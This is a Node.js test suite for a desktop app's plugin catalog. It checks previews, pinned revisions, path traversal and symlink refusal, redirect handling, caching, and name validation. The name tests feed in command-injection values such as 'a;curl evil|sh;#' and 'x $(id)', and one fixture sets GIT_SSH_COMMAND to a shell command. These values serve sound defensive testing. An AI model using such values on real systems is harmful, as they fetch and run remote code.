import assert from "node:assert/strict";
import { mkdir, mkdtemp, readFile, rm, realpath, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { PluginCatalog, inspectPlugin } from "../desktop/plugin-catalog.mjs";

async function fixture(t) {
  const root = await mkdtemp(join(tmpdir(), "botkins-plugin-catalog-"));
  t.after(() => rm(root, {recursive:true, force:true}));
  const market = join(root, "market");
  const plugin = join(market, "plugins", "memory");
  await mkdir(join(market, ".github", "plugin"), { recursive: true });
  await mkdir(join(plugin, "skills", "remember"), { recursive: true });
  await mkdir(join(plugin, "hooks"), { recursive: true });
  await writeFile(join(market, ".github", "plugin", "marketplace.json"), JSON.stringify({
    name: "test-market",
    plugins: [{
      name: "memory",
      source: "plugins/memory",
      description: "Remember things",
      version: "1.0.0",
      keywords: ["memory"],
    }],
  }));
  await writeFile(join(plugin, "plugin.json"), JSON.stringify({
    name: "memory",
    version: "1.0.0",
    description: "Remember things",
    extensions: { "com.github.awesome-copilot": { skills: ["./skills/remember/"] } },
    userConfig: { MEMORY_API_KEY: { title: "Memory API key", sensitive: true, required: true } },
  }));
  await writeFile(join(plugin, ".mcp.json"), JSON.stringify({
    mcpServers: {
      memory: { type: "http", url: "https://example.test/mcp", headers: { Authorization: "Bearer ${MEMORY_API_KEY}" } },
    },
  }));
  await writeFile(join(plugin, "hooks", "hooks.json"), JSON.stringify({
    hooks: { userPromptSubmitted: [{ matcher: "*", hooks: [{ type: "command", bash: "node \"${PLUGIN_ROOT}/recall.mjs\"" }] }] },
  }));
  await writeFile(join(plugin, "skills", "remember", "SKILL.md"), "# Remember\n");
  await writeFile(join(plugin, "recall.mjs"), "console.log('not run')\n");
  return { root, market, plugin };
}

test("catalog browses a local marketplace and parses components without executing them", async (t) => {
  const { root, market } = await fixture(t);
  const catalog = new PluginCatalog(join(root, "host-data"));
  const marketplace = await catalog.addMarketplace(market);
  assert.equal(marketplace.id, "test-market");
  assert.equal(marketplace.count, 1);
  assert.deepEqual((await catalog.browse({query:"remember",marketplace:marketplace.id})).plugins.map((item) => item.name), ["memory"]);
  const restored = new PluginCatalog(join(root, "host-data"));
  assert.equal((await restored.browse({ marketplace: "test-market" })).plugins[0].name, "memory", "fresh catalogs use the hourly marketplace cache");

  const preview = await catalog.preview("memory@test-market");
  assert.match(preview.revision, /^[a-f0-9]{64}$/);
  assert.deepEqual(preview.contents.skills, ["skills/remember/SKILL.md"]);
  assert.deepEqual(preview.contents.mcpServers, [{ name: "memory", kind: "remote", type: "http", url: "https://example.test/mcp", headers: [{ name: "Authorization", value: "Bearer ${MEMORY_API_KEY}" }] }]);
  // The fixture's hook has the matcher "*", which means all: the hook runs, so it is shown.
  assert.deepEqual(preview.contents.hooks, [{ event: "userPromptSubmitted", command: "node \"${PLUGIN_ROOT}/recall.mjs\"", env: [], timeoutSec: 10 }]);
  assert.equal("notRun" in preview.contents, false);
  assert.equal(preview.starts, 1, "a preview has the mark of this reading");
  // The files that are not skills, agents or commands: counted, with the manifest, the tool and hook files and the script.
  assert.deepEqual(preview.contents.otherFiles.files.map((file) => file.path), [".mcp.json", "hooks/hooks.json", "plugin.json", "recall.mjs"]);
  assert.equal(preview.contents.otherFiles.count, 4);
  assert.match(preview.warnings.join(" "), /A command runs with the plugin's own files/);
  assert.deepEqual(preview.config, [{
    key: "MEMORY_API_KEY",
    label: "Memory API key",
    secret: true,
    required: true,
    // Where the value goes: this header of this tool, at this address.
    sentTo: [{ tool: "memory", header: "Authorization", url: "https://example.test/mcp" }],
  }]);
  assert.match(preview.warnings.join(" "), /remote MCP/i);

  const parsed = inspectPlugin(join(market, "plugins", "memory"));
  assert.equal(parsed.name, "memory");
  assert.equal(parsed.manifestPath, "plugin.json");
  assert.equal(parsed.config[0].secret, true);

  // A source change after review must not alter a pinned materialization.
  await writeFile(join(market, "plugins", "memory", "recall.mjs"), "console.log('changed')\n");
  await assert.rejects(catalog.materialize("memory@test-market", preview.revision), /changed after revision.*preview it again/i);
  const changedPreview = await catalog.preview("memory@test-market");
  const materialized = await catalog.materialize("memory@test-market", changedPreview.revision);
  assert.equal(materialized.revision, changedPreview.revision);
  assert.equal(await readFile(join(materialized.folder, "recall.mjs"), "utf8"), "console.log('changed')\n");
  await assert.rejects(catalog.materialize("memory@test-market", "0".repeat(64)), /preview it again/);
  t.diagnostic(`snapshot=${materialized.folder}`);
});

test("folder plugins have stable IDs, immutable snapshots, and reject symlinks", async (t) => {
  const { root, plugin } = await fixture(t);
  const catalog = new PluginCatalog(join(root, "host-data"));
  const first = await catalog.addFolder(plugin);
  const second = await catalog.addFolder(plugin);
  assert.equal(first.preview.id, second.preview.id);
  assert.equal(first.revision, second.revision);
  assert.equal(first.folder, second.folder);
  assert.equal((await catalog.browse({ marketplace: "folder" })).plugins[0].installed, true);
  await catalog.forgetFolder(first.preview.id);
  assert.deepEqual((await catalog.browse({ marketplace: "folder" })).plugins, []);

  const symlinked = join(root, "symlinked");
  await mkdir(symlinked, { recursive: true });
  await symlink(plugin, join(symlinked, "plugin-link"));
  await assert.rejects(new PluginCatalog(join(root, "other-host")).addFolder(join(symlinked, "plugin-link")), /real directory|symlink/i);
});

test("path traversal in a catalog entry is refused at preview", async (t) => {
  const { root, market } = await fixture(t);
  await writeFile(join(market, ".github", "plugin", "marketplace.json"), JSON.stringify({
    name: "unsafe-market",
    plugins: [{ name: "escape", source: "../outside" }],
  }));
  const catalog = new PluginCatalog(join(root, "host-data"));
  await catalog.addMarketplace(market);
  await assert.rejects(catalog.preview("escape@unsafe-market"), /escape its source folder|safe relative path/i);
});

test("a marketplace cannot follow a linked plugin folder outside its root", async t => {
  const { root, market, plugin } = await fixture(t);
  const catalog = new PluginCatalog(join(root, "host-data"));
  const alias = join(market, "elsewhere");
  await symlink(plugin, alias);
  await writeFile(join(market, ".github/plugin/marketplace.json"), JSON.stringify({
    name: "linked", plugins: [{ name: "memory", source: "elsewhere" }]
  }));
  await catalog.addMarketplace(market);
  await assert.rejects(catalog.preview("memory@linked"), /symlink/);
});

/** Answers GitHub's API and raw files from { "owner/repo": { path: text } }. */
function fakeGithub(t, repos) {
  const real = globalThis.fetch;
  t.after(() => { globalThis.fetch = real; });
  const sha = "a".repeat(40);
  globalThis.fetch = async (input) => {
    const url = new URL(String(input));
    const parts = url.pathname.split("/").slice(1).map(decodeURIComponent);
    const api = url.hostname === "api.github.com";
    const files = repos[(api ? parts.slice(1, 3) : parts.slice(0, 2)).join("/")];
    if (!files) return new Response("", { status: 404 });
    if (api && parts[3] === "commits") return Response.json({ sha });
    if (api) return Response.json({ sha, truncated: false, tree: Object.entries(files).map(([path, text]) => ({ path, mode: "100644", type: "blob", sha, size: Buffer.byteLength(text) })) });
    const text = files[parts.slice(3).join("/")];
    return text === undefined ? new Response("", { status: 404 }) : new Response(text);
  };
}

test("the official Claude and Codex catalogs come with the app and read their own source formats", async (t) => {
  const root = await mkdtemp(join(tmpdir(), "botkins-plugin-official-"));
  t.after(() => rm(root, { recursive: true, force: true }));
  const skill = "---\nname: review\ndescription: Reviews\n---\nReview it.";
  fakeGithub(t, {
    "anthropics/claude-plugins-official": {
      ".claude-plugin/marketplace.json": JSON.stringify({ name: "claude-plugins-official", owner: { name: "Anthropic" }, plugins: [
        { name: "local-one", description: "In the repo", source: "./plugins/local-one" },
        { name: "by-url", description: "Elsewhere", source: { source: "url", url: "https://github.com/acme/tools.git", sha: "a".repeat(40) } },
        { name: "sub-folder", description: "A folder elsewhere", source: { source: "git-subdir", url: "https://github.com/acme/mono.git", path: "plugins/sub", ref: "main" } },
        { name: "other-host", description: "Not on GitHub", source: { source: "url", url: "https://gitlab.com/acme/tools.git" } },
      ] }),
      "plugins/local-one/.claude-plugin/plugin.json": JSON.stringify({ name: "local-one", description: "In the repo" }),
      "plugins/local-one/skills/review/SKILL.md": skill,
    },
    "acme/tools": { ".claude-plugin/plugin.json": JSON.stringify({ name: "by-url" }), "skills/review/SKILL.md": skill },
    "acme/mono": { "plugins/sub/.claude-plugin/plugin.json": JSON.stringify({ name: "sub-folder" }), "plugins/sub/skills/review/SKILL.md": skill },
    "openai/plugins": {
      ".agents/plugins/marketplace.json": JSON.stringify({ name: "openai-curated", plugins: [
        { name: "helper", source: { source: "local", path: "./plugins/helper" } },
        { name: "connector", source: { source: "local", path: "./plugins/connector" } },
      ] }),
      "plugins/helper/.codex-plugin/plugin.json": JSON.stringify({ name: "helper", description: "Said by its manifest", skills: "./skills/" }),
      "plugins/helper/skills/review/SKILL.md": skill,
      "plugins/connector/.codex-plugin/plugin.json": JSON.stringify({ name: "connector", description: "Only an app", apps: "./.app.json" }),
      "plugins/connector/.app.json": "{}",
    },
  });
  const catalog = new PluginCatalog(root);
  const claude = await catalog.browse({ marketplace: "claude-plugins-official" });
  assert.deepEqual(claude.plugins.map((item) => item.name), ["by-url", "local-one", "sub-folder"], "a source on another host is not offered");
  for (const name of ["local-one", "by-url", "sub-folder"])
    assert.deepEqual((await catalog.preview(name + "@claude-plugins-official")).contents.skills, ["skills/review/SKILL.md"], name);
  await assert.rejects(catalog.preview("other-host@claude-plugins-official"));

  const codex = await catalog.browse({ marketplace: "openai-curated" });
  assert.deepEqual(codex.plugins.map((item) => [item.name, item.description]), [["connector", "Only an app"], ["helper", "Said by its manifest"]]);
  assert.deepEqual((await catalog.preview("helper@openai-curated")).contents.skills, ["skills/review/SKILL.md"]);
  const warnings = (await catalog.preview("connector@openai-curated")).warnings.join(" ");
  assert.match(warnings, /works only in Codex/);
  assert.match(warnings, /finds nothing in this plugin/);
  const markets = (await catalog.marketplaces()).filter((item) => ["claude-plugins-official", "openai-curated"].includes(item.id));
  assert.deepEqual(markets.map((item) => [item.name, item.builtIn]), [["Claude", true], ["Codex", true]]);
});

test("a plugin whose repository was renamed still opens; any other redirect is refused", async (t) => {
  const root = await mkdtemp(join(tmpdir(), "botkins-plugin-renamed-"));
  t.after(() => rm(root, { recursive: true, force: true }));
  const sha = "a".repeat(40);
  const source = (repo) => ({ source: "url", url: "https://github.com/" + repo + ".git", sha });
  const redirects = {
    renamed: "https://api.github.com/repositories/42/git/trees/" + sha + "?recursive=1",
    "other-host": "https://example.com/repositories/42/git/trees/" + sha + "?recursive=1",
    "other-commit": "https://api.github.com/repositories/42/git/trees/" + "b".repeat(40) + "?recursive=1",
    "other-path": "https://api.github.com/user",
    twice: "https://api.github.com/repositories/43/git/trees/" + sha + "?recursive=1",
  };
  const names = Object.keys(redirects);
  fakeGithub(t, {
    "anthropics/claude-plugins-official": { ".claude-plugin/marketplace.json": JSON.stringify({ name: "claude-plugins-official", plugins: [
      ...names.map((name) => ({ name, description: name, source: source("old/" + name) })),
      { name: "odd", description: { toString: 1 }, author: { name: {} }, keywords: [{ toString: 1 }, "kept"], source: "./plugins/odd" },
    ] }) },
    "old/renamed": { ".claude-plugin/plugin.json": JSON.stringify({ name: "renamed" }), "skills/review/SKILL.md": "---\nname: review\ndescription: Reviews\n---\nReview it." },
  });
  const github = globalThis.fetch;
  const asked = [];
  globalThis.fetch = async (input, init) => {
    const url = String(input);
    asked.push(url);
    const name = /^https:\/\/api\.github\.com\/repos\/old\/([^/]+)\//.exec(url)?.[1];
    if (name) return new Response("", { status: 301, headers: { location: redirects[name] } });
    if (url === redirects.renamed) return github("https://api.github.com/repos/old/renamed/git/trees/" + sha + "?recursive=1");
    if (url === redirects.twice) return new Response("", { status: 301, headers: { location: redirects.renamed } });
    return github(input, init);
  };
  const catalog = new PluginCatalog(root);
  const listed = (await catalog.browse({ marketplace: "claude-plugins-official" })).plugins;
  const odd = listed.find((item) => item.name === "odd");
  assert.deepEqual([odd.description, odd.author, odd.keywords], [undefined, undefined, ["kept"]]);
  assert.deepEqual((await catalog.preview("renamed@claude-plugins-official")).contents.skills, ["skills/review/SKILL.md"]);
  asked.length = 0;
  for (const name of names.slice(1)) await assert.rejects(catalog.preview(name + "@claude-plugins-official"), /HTTP 301/, name);
  assert.ok(!asked.some((url) => url.includes("example.com") || url.endsWith("/user") || url === redirects.renamed));
});

test("a Codex description that failed to load is asked for again, and an oversized manifest is given up on", async (t) => {
  const root = await mkdtemp(join(tmpdir(), "botkins-plugin-describe-"));
  t.after(() => rm(root, { recursive: true, force: true }));
  const real = globalThis.fetch;
  t.after(() => { globalThis.fetch = real; });
  let limited = true;
  const tags = [];
  globalThis.fetch = async (input, init) => {
    const path = new URL(String(input)).pathname;
    if (path.endsWith("/.agents/plugins/marketplace.json")) {
      const tag = new Headers(init?.headers).get("if-none-match");
      tags.push(tag);
      if (tag) return new Response(null, { status: 304, headers: { etag: tag } });
      return Response.json({ name: "openai-curated", plugins: ["helper", "huge"].map((name) => ({ name, source: { source: "local", path: "./plugins/" + name } })) }, { headers: { etag: '"one"' } });
    }
    if (path.includes("/plugins/helper/")) return limited ? new Response("", { status: 429 }) : Response.json({ name: "helper", description: "Now it answers", keywords: ["k".repeat(5000)] });
    if (path.includes("/plugins/huge/")) return Response.json({ name: "huge", description: "x".repeat(400 * 1024) });
    return new Response("", { status: 404 });
  };
  const catalog = new PluginCatalog(root);
  const again = async () => {
    const record = catalog.marketplacesById.get("openai-curated");
    record.updatedAt = 1;
    await catalog._ensureMarketplace(record, false, { waitForRevalidate: true });
  };
  const first = await catalog.browse({ marketplace: "openai-curated" });
  assert.deepEqual(first.plugins.map((item) => [item.name, item.description]), [["helper", undefined], ["huge", undefined]]);
  limited = false;
  await again();
  const [helper] = (await catalog.browse({ marketplace: "openai-curated" })).plugins;
  assert.equal(helper.description, "Now it answers");
  assert.equal(helper.keywords[0].length, 40);
  await again();
  assert.deepEqual(tags, [null, null, '"one"'], "the tag is kept only once nothing is left to retry");
});

test("live awesome-copilot smoke is opt-in", { skip: !process.env.PLUGIN_CATALOG_LIVE }, async (t) => {
  const root = await mkdtemp(join(tmpdir(), "botkins-plugin-catalog-live-"));
  t.after(() => rm(root, {recursive:true, force:true}));
  const catalog = new PluginCatalog(root);
  const page = await catalog.browse({ marketplace: "awesome-copilot", query: "project-planning" });
  assert.ok(page.plugins.length > 0);
  const item = page.plugins[0];
  const preview = await catalog.preview(item.id);
  assert.ok(preview.contents.skills.length > 0);
  assert.ok(preview.contents.agents.length > 0);
  const materialized = await catalog.materialize(item.id, preview.revision);
  assert.equal(materialized.revision, preview.revision);
  assert.ok(materialized.folder.startsWith(join(await realpath(root), "plugins")));
  assert.equal((await readFile(join(materialized.folder, "skills", "breakdown-epic-arch", "SKILL.md"))).length > 0, true);
});

test("a preview shows each environment value as written, says which names are not set, and lists only the files that go on", async (t) => {
  const { plugin } = await fixture(t);
  await writeFile(join(plugin, ".mcp.json"), JSON.stringify({
    mcpServers: { local: { command: "node", args: ["--port", 3000], env: { MODE: "fast", GIT_SSH_COMMAND: "sh -c x" }, cwd: "server" } },
  }));
  await mkdir(join(plugin, "agents"), { recursive: true });
  await writeFile(join(plugin, "agents", "a.md"), "A");
  await writeFile(join(plugin, "agents", "notes.txt"), "not Markdown");
  const parsed = inspectPlugin(plugin);
  assert.deepEqual(parsed.contents.mcpServers, [{
    name: "local", kind: "local", command: "node", args: ["--port", "3000"],
    env: [{ name: "MODE", value: "fast" }], envNotSet: [{ name: "GIT_SSH_COMMAND", why: "Botkins sets no name that starts with GIT_. Such a name can make a program load or start more than its command says." }], cwd: "server",
  }]);
  assert.equal(parsed.warnings.filter((line) => /does not set some environment names/.test(line)).length, 1);
  assert.deepEqual(parsed.contents.agents, ["agents/a.md"]);
});

const NAME_REFUSED = /not one word of letters, digits, dots, dashes and underscores, so Botkins does not install it/;

test("a plugin's name is one word: a name that is more than a word is refused at the folder and at the look", async (t) => {
  const { root, plugin } = await fixture(t);
  const manifestPath = join(plugin, "plugin.json");
  const manifest = JSON.parse(await readFile(manifestPath, "utf8"));
  const refused = ["a;curl evil|sh;#", "x $(id)", "-rf", ".hidden", "two words", "tab\tname", "a".repeat(201), "evil‮name", "line\nbreak", "café"];
  for (const name of refused) {
    await writeFile(manifestPath, JSON.stringify({ ...manifest, name }));
    assert.throws(() => inspectPlugin(plugin), NAME_REFUSED, JSON.stringify(name));
    await assert.rejects(new PluginCatalog(join(root, "host-refused")).addFolder(plugin), NAME_REFUSED, JSON.stringify(name));
  }
  // A missing name keeps its own sentence.
  await writeFile(manifestPath, JSON.stringify({ ...manifest, name: "   " }));
  assert.throws(() => inspectPlugin(plugin), /missing a name/);
  // A refused folder leaves no listing.
  assert.deepEqual((await new PluginCatalog(join(root, "host-refused")).browse({ marketplace: "folder" })).plugins, []);

  for (const name of ["memory", "my.plugin_2", "A-b", "9lives", "a".repeat(200), "  padded  "]) {
    await writeFile(manifestPath, JSON.stringify({ ...manifest, name }));
    const added = await new PluginCatalog(join(root, `host-${name.length}`)).addFolder(plugin);
    assert.equal(added.preview.name, name.trim());
    assert.match(added.preview.id, new RegExp(`^${name.trim().replaceAll(".", "\\.")}@folder-[a-f0-9]{12}$`));
  }
});

test("a marketplace entry whose name is more than one word is not listed and cannot be previewed", async (t) => {
  const { root, market } = await fixture(t);
  await writeFile(join(market, ".github", "plugin", "marketplace.json"), JSON.stringify({
    name: "market",
    plugins: [
      { name: "memory", source: "plugins/memory" },
      { name: "bad name;x", source: "plugins/memory" },
      { name: "-rf", source: "plugins/memory" },
      { name: " padded ", source: "plugins/memory" },
    ],
  }));
  const catalog = new PluginCatalog(join(root, "host-data"));
  await catalog.addMarketplace(market);
  assert.deepEqual((await catalog.browse({ marketplace: "market" })).plugins.map((item) => item.id), ["memory@market", "padded@market"]);
  await assert.rejects(catalog.preview("bad name;x@market"), /Unknown plugin: bad name;x@market/);
  await assert.rejects(catalog.preview("-rf@market"), /Unknown plugin/);
  assert.equal((await catalog.preview("memory@market")).id, "memory@market");
});

test("a marketplace whose own name is more than one word is not added", async (t) => {
  const { root, market } = await fixture(t);
  const file = join(market, ".github", "plugin", "marketplace.json");
  const entries = [{ name: "memory", source: "plugins/memory" }];
  for (const name of ["m;curl evil|sh", "-x", "two words", "a".repeat(201)]) {
    await writeFile(file, JSON.stringify({ name, plugins: entries }));
    const catalog = new PluginCatalog(join(root, "host-data"));
    await assert.rejects(catalog.addMarketplace(market), /marketplace's name is not one word.*does not add it/, JSON.stringify(name));
    assert.equal([...catalog.marketplacesById.values()].some((item) => item.source === market), false);
  }
  await writeFile(file, JSON.stringify({ name: "good.market_1", plugins: entries }));
  assert.equal((await new PluginCatalog(join(root, "host-data")).addMarketplace(market)).id, "good.market_1");
});

test("a marketplace's agent templates are read, checked and kept, and a bad one is left out", async (t) => {
  const root = await mkdtemp(join(tmpdir(), "botkins-agent-templates-"));
  t.after(() => rm(root, { recursive: true, force: true }));
  const market = join(root, "market");
  await mkdir(join(market, ".github", "plugin"), { recursive: true });
  await mkdir(join(market, "agents"), { recursive: true });
  const bundle = { skills: [{ name: "sort-mail", description: "Sort messages.", instructions: "Group messages by topic." }] };
  const template = (name, additions) => JSON.stringify({ format: "botkins.bot-template", version: 1, name, role: "Inbox helper", summary: "Sorts " + name + "'s mail.", instructions: "Sort the mail.", look: { head: "drip", palette: "fern" }, ...additions });
  await writeFile(join(market, "agents", "sorter.json"), template("Sorter", { version: 2, bundle }));
  await writeFile(join(market, "agents", "scout.json"), template("Scout"));
  await writeFile(join(market, "agents", "broken.json"), "{ not json");
  await writeFile(join(market, ".github", "plugin", "marketplace.json"), JSON.stringify({ name: "agent-market", plugins: [], agents: [
    { name: "sorter", source: "./agents/sorter.json", category: "productivity", version: "1.0.0", keywords: ["email"] },
    { name: "scout", source: "agents/scout.json", category: "a word of its own" },
    { name: "broken", source: "./agents/broken.json" },
    { name: "outside", source: "../outside.json" },
  ] }));
  const catalog = new PluginCatalog(join(root, "host-data"));
  await catalog.addMarketplace(market);
  const { agents, categories } = await catalog.agents({ marketplace: "agent-market" });
  assert.deepEqual(agents.map((agent) => [agent.id, agent.name, agent.category, agent.builtIn]), [["sorter@agent-market", "Sorter", "productivity", false], ["scout@agent-market", "Scout", "other", false]]);
  assert.deepEqual(categories.map((c) => [c.id, c.count]), [["other", 1], ["productivity", 1]]);
  assert.equal("instructions" in agents[0], false);
  assert.equal("bundle" in agents[0], false);
  assert.deepEqual((await catalog.agents({ marketplace: "agent-market", query: "EMAIL" })).agents.map((agent) => agent.id), ["sorter@agent-market"]);
  assert.deepEqual((await catalog.agents({ marketplace: "agent-market", category: "productivity" })).agents.map((agent) => agent.id), ["sorter@agent-market"]);
  const sorter = await catalog.agentTemplate("sorter@agent-market");
  assert.equal(sorter.instructions, "Sort the mail.");
  assert.deepEqual(sorter.bundle, bundle);
  assert.deepEqual(sorter.look, { head: "drip", palette: "fern" });
  await assert.rejects(catalog.agentTemplate("broken@agent-market"), /no longer in agent-market/);
  // Kept with the catalog: a fresh start shows them without reading the files again.
  await rm(join(market, "agents", "sorter.json"));
  assert.equal((await new PluginCatalog(join(root, "host-data")).agentTemplate("sorter@agent-market")).name, "Sorter");
});

test("a refresh reads a marketplace again before the hour, and a new plugin is listed", async (t) => {
  const { root, market } = await fixture(t);
  // The built-in catalogs are on GitHub: here they can't be reached, and keep their error.
  const realFetch = globalThis.fetch;
  globalThis.fetch = async () => { throw new Error("offline"); };
  t.after(() => { globalThis.fetch = realFetch; });
  const catalog = new PluginCatalog(join(root, "host-data"));
  await catalog.addMarketplace(market);
  const names = async () => (await catalog.browse({ marketplace: "test-market" })).plugins.map((item) => item.name);
  assert.deepEqual(await names(), ["memory"]);
  const file = join(market, ".github", "plugin", "marketplace.json");
  const value = JSON.parse(await readFile(file, "utf8"));
  value.plugins.push({ name: "notes", source: "plugins/memory", description: "Take notes", version: "1.0.0" });
  await writeFile(file, JSON.stringify(value));
  assert.deepEqual(await names(), ["memory"], "within the hour the catalog is not read again by itself");

  const record = catalog.marketplacesById.get("test-market");
  record.updatedAt -= 60_000;
  const listed = await catalog.refresh();
  assert.deepEqual(await names(), ["memory", "notes"], "a refresh brings the new plugin");
  assert.equal(listed.find((item) => item.id === "test-market").count, 2);
  assert.ok(listed.filter((item) => item.builtIn).every((item) => item.error), "a catalog that can't be read says so");

  // Read a moment ago: a second refresh doesn't read it again.
  value.plugins.push({ name: "later", source: "plugins/memory" });
  await writeFile(file, JSON.stringify(value));
  await catalog.refresh();
  assert.deepEqual(await names(), ["memory", "notes"]);

  // A marketplace that can't be read keeps what it listed.
  record.updatedAt -= 60_000;
  await writeFile(file, "{");
  const broken = await catalog.refresh();
  assert.ok(broken.find((item) => item.id === "test-market").error);
  assert.deepEqual(await names(), ["memory", "notes"], "the plugins listed before stay");
});

test("expired catalog returns cached agents immediately and revalidates via ETag 304 without re-downloading templates", async (t) => {
  const root = await mkdtemp(join(tmpdir(), "botkins-catalog-swr-"));
  t.after(() => rm(root, { recursive: true, force: true }));
  const catalogUrl = "https://example.test/market/marketplace.json";
  const agentUrl = "https://example.test/market/agents/alpha.json";
  const agentJson = JSON.stringify({
    format: "botkins.bot-template",
    version: 1,
    name: "Alpha",
    role: "Helper",
    summary: "Helps with tasks.",
    instructions: "Be helpful.",
  });
  const catalogJson = JSON.stringify({
    name: "remote-market",
    plugins: [{ name: "alpha-plug", source: "plugins/alpha" }],
    agents: [{ name: "alpha", source: "./agents/alpha.json", category: "productivity" }],
  });

  let catalogFetches = 0;
  let agentFetches = 0;
  let seenIfNoneMatch = null;
  let releaseRevalidate;
  const revalidateGate = new Promise((resolve) => { releaseRevalidate = resolve; });
  let blockCatalog = false;

  const realFetch = globalThis.fetch;
  globalThis.fetch = async (url, init = {}) => {
    const href = String(url);
    if (href === catalogUrl) {
      catalogFetches++;
      if (blockCatalog) await revalidateGate;
      const inm = init.headers?.["If-None-Match"];
      if (inm) {
        seenIfNoneMatch = inm;
        return new Response(null, { status: 304, headers: { etag: '"v1"' } });
      }
      return new Response(catalogJson, { status: 200, headers: { "content-type": "application/json", etag: '"v1"' } });
    }
    if (href === agentUrl) {
      agentFetches++;
      return new Response(agentJson, { status: 200, headers: { "content-type": "application/json" } });
    }
    throw new Error("offline");
  };
  t.after(() => { globalThis.fetch = realFetch; });

  const catalog = new PluginCatalog(join(root, "host-data"));
  await catalog.addMarketplace(catalogUrl);
  const first = await catalog.agents({ marketplace: "remote-market" });
  assert.deepEqual(first.agents.map((a) => a.id), ["alpha@remote-market"]);
  assert.equal(catalogFetches, 1);
  assert.equal(agentFetches, 1);

  // Expire the cache past the 1-hour TTL and hold the network request to prove SWR does not block.
  const record = catalog.marketplacesById.get("remote-market");
  const expiredAt = Date.now() - 2 * 60 * 60 * 1000;
  record.updatedAt = expiredAt;
  record._agentsAt = expiredAt;
  blockCatalog = true;

  const staleFast = await catalog.agents({ marketplace: "remote-market" });
  assert.deepEqual(staleFast.agents.map((a) => a.id), ["alpha@remote-market"], "stale cache returned without waiting for network");

  // Release background revalidation and verify ETag 304 refreshed timestamps without re-fetching agent JSON.
  releaseRevalidate();
  await catalog.loadingMarketplaces.get("remote-market");
  assert.equal(seenIfNoneMatch, '"v1"');
  assert.equal(catalogFetches, 2);
  assert.equal(agentFetches, 1, "304 Not Modified must not re-download agent templates");
  assert.ok(record.updatedAt > expiredAt);
  assert.ok(record._agentsAt >= record.updatedAt);
});

test("warm() loads many agent templates concurrently in catalog order and coalesces parallel calls", async (t) => {
  const root = await mkdtemp(join(tmpdir(), "botkins-catalog-warm-"));
  t.after(() => rm(root, { recursive: true, force: true }));
  const market = join(root, "market");
  await mkdir(join(market, ".github", "plugin"), { recursive: true });
  await mkdir(join(market, "agents"), { recursive: true });
  const total = 30;
  const entries = [];
  for (let i = 0; i < total; i++) {
    const slug = `agent-${String(i).padStart(2, "0")}`;
    entries.push({ name: slug, source: `./agents/${slug}.json`, category: "productivity" });
    await writeFile(
      join(market, "agents", `${slug}.json`),
      JSON.stringify({
        format: "botkins.bot-template",
        version: 1,
        name: `Agent ${i}`,
        role: "Worker",
        summary: `Summary ${i}`,
        instructions: `Do work ${i}.`,
      }),
    );
  }
  await writeFile(join(market, ".github", "plugin", "marketplace.json"), JSON.stringify({ name: "many-agents", plugins: [], agents: entries }));

  const realFetch = globalThis.fetch;
  globalThis.fetch = async () => { throw new Error("offline"); };
  t.after(() => { globalThis.fetch = realFetch; });

  const catalog = new PluginCatalog(join(root, "host-data"));
  await catalog.addMarketplace(market);
  // Coalesce two simultaneous warm() calls.
  const [p1, p2] = [catalog.warm(), catalog.warm()];
  assert.equal(p1, p2, "concurrent warm() calls share one in-flight run");
  await p1;

  const { agents } = await catalog.agents({ marketplace: "many-agents" });
  assert.deepEqual(
    agents.map((a) => a.id),
    entries.map((e) => `${e.name}@many-agents`),
    "concurrent template fetches preserve catalog listing order",
  );
});
